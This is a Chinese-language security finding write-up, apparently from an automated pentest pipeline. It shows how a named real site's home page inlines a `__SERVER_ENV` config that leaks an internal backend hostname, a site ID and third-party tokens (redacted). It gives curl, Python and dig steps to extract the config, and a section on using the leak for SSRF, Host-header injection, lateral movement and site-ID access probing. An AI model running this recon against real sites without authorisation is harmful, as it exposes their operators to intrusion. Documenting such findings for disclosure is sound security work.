# 首页内联 `__SERVER_ENV` 泄露源站内网拓扑与第三方凭据

> 实例：www.12bangkok.com 的 `/th`（task#241 / finding_id=3233）。零认证、单发 GET 首页 HTML 即可。

## 前置条件
- 只要求目标首页/任一语言路由公网可达
- 无需账号 / Cookie / Token（全匿名）
- `curl -sk --noproxy '*'` 直连更稳（走代理可能被改写，但本例经 CDN 边缘也能读到）

## 步骤 1：抓首页并定位内联配置块（一条命令定生死）
```bash
curl -sk --noproxy '*' -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  "https://<HOST>/<lang>" -o home.html
ls -l home.html          # 本例 705,806 字节
grep -o '__SERVER_ENV' home.html
grep -o 'window\.__ENV' home.html
```
```http
HTTP/2 200
content-type: text/html; charset=utf-8
x-middleware-rewrite: /<lang>/home-static/<site>
x-px: ms <edge-id>(origin)
```
> 响应头里若出现 `x-px` / `x-middleware-*` 这类边缘 CDN 与 SSR 中间件指纹，说明配置是在**服务端渲染时内联下发**的，不是静态文件缓存。

## 步骤 2：抽出配置（判据）
```bash
python3 - <<'PY'
import re, json, html
s = open('home.html', encoding='utf-8', errors='ignore').read()
m = re.search(r'<script id="__SERVER_ENV"[^>]*>\s*window\.__ENV\s*=\s*(\{.*?\})\s*;?\s*</script>', s, re.S)
d = json.loads(html.unescape(m.group(1)))
print(len(d), 'keys')
for k, v in d.items():
    print(f'{k} = {v}')
json.dump(d, open('env_raw.json','w'), ensure_ascii=False, indent=1)
PY
```
命中形态（键名按目标不同，以下为实际出现过的类别）：
```json
{
 "ENV_DB_HOST": "http://<internal-svc-name>.api:80",
 "SITE_ID": "101",
 "PUBLISH_DOMAIN": "<另一对外域名>.com",
 "ENV": "<env-name>-prod",
 "APP_VERSION": "...",
 "DATADOG_CLIENT_TOKEN": "<REDACTED>",
 "DATADOG_APPLICATION_ID": "<REDACTED>",
 "ADJUST_TOKEN": "<REDACTED>",
 "LIVECHAT_LICENSE": "<REDACTED>",
 "GOOGLE_ANALYTICS_ID": "...",
 ...  共 33 个键
}
```

## 步骤 3：验证内网主机名确实是内网（证明拓扑价值）
```bash
dig +short <internal-svc-name>.api A
# 空结果 / NXDOMAIN ⇒ 该名只在源站集群内解析，公网不可达
```
判据：`ENV_DB_HOST` 这种「服务名 + 内部端口」的组合在公网 DNS 无解析，说明它指向源站内部的服务发现命名（`<svc>-<zone>-<n>.api` 形态常见于 k8s/Consul），不是给浏览器用的。

---

## 判据汇总
1. 首页 HTML 含 `<script id="__SERVER_ENV">` 且 `window.__ENV` 为合法 JSON；
2. JSON 中含**内部服务名/内网端口**（`http://<name>.api:80` 之类）而非纯公网 URL；
3. 第三方凭据类键（token / license / app id）与业务配置键同处一块，且无任何认证即可读。

三条同时成立 ⇒ 这是一次服务端「把整份运行时配置当模板变量塞进 HTML」的实现错误，不是有意下发的公开配置。

## 情报价值（怎么用）
- `ENV_DB_HOST` 给出**内网后端主机名 + 端口**：是 Host 头注入 / SSRF / 内网横向的直接目标，也可用于判断该站的服务发现命名规则（同类目标可据此猜 `*-bf-*`、`*-api` 等命名）
- `PUBLISH_DOMAIN` 往往是**另一条对外域名**（同一套代码的多站点发布），是扩大攻击面的现成域名
- `SITE_ID` 可用于多租户/多站点接口的越权探测（换 site id 打同一 API）
- 第三方 token（分析/客服/归因类，多为 public client token）单独看危害有限，但组合 `DATADOG_APPLICATION_ID` 之类可精确构造上报/投递；若出现**服务端 token**（非 pub* 前缀）则应升级定级
- `ENV=<x>-prod` 明确了这是生产环境而非预发，价值判定不下调

## 边界 / 证伪
- 若 `__ENV` 只含公网可见的 CDN 域名与站点名、无任何内部服务名与凭据 ⇒ 属正常的公开配置下发，本结论不成立
- public client token（如 `pub<hex>` 前缀的 Datadog RUM token）本身设计上就是给浏览器的，单独泄露不构成严重问题；本条价值主要来自 `ENV_DB_HOST` 内网拓扑
- 是否可利用取决于该内网服务名能否被其他入口（Host 头、SSRF、回调地址）引用，本次未做进一步验证

## 失败常见原因
| 现象 | 原因 |
|---|---|
| 首页 200 但 grep 不到 `__SERVER_ENV` | 该构建把配置改成了独立 `/config.js` 或 runtime-config 接口；改抓那些 |
| 拿到的是压缩后的 HTML，正则匹配不到 | 先 `python3 -c "import sys,re;..."` 用 `re.S` 跨行匹配，别用 grep 单行 |
| 首页重定向到别的语言路由 | 跟随 `-L` 或直接抓 `<lang>` 前缀路径 |
| 经代理得到空 body / 挑战页 | 加 `--noproxy '*'` 直连，或换出口 |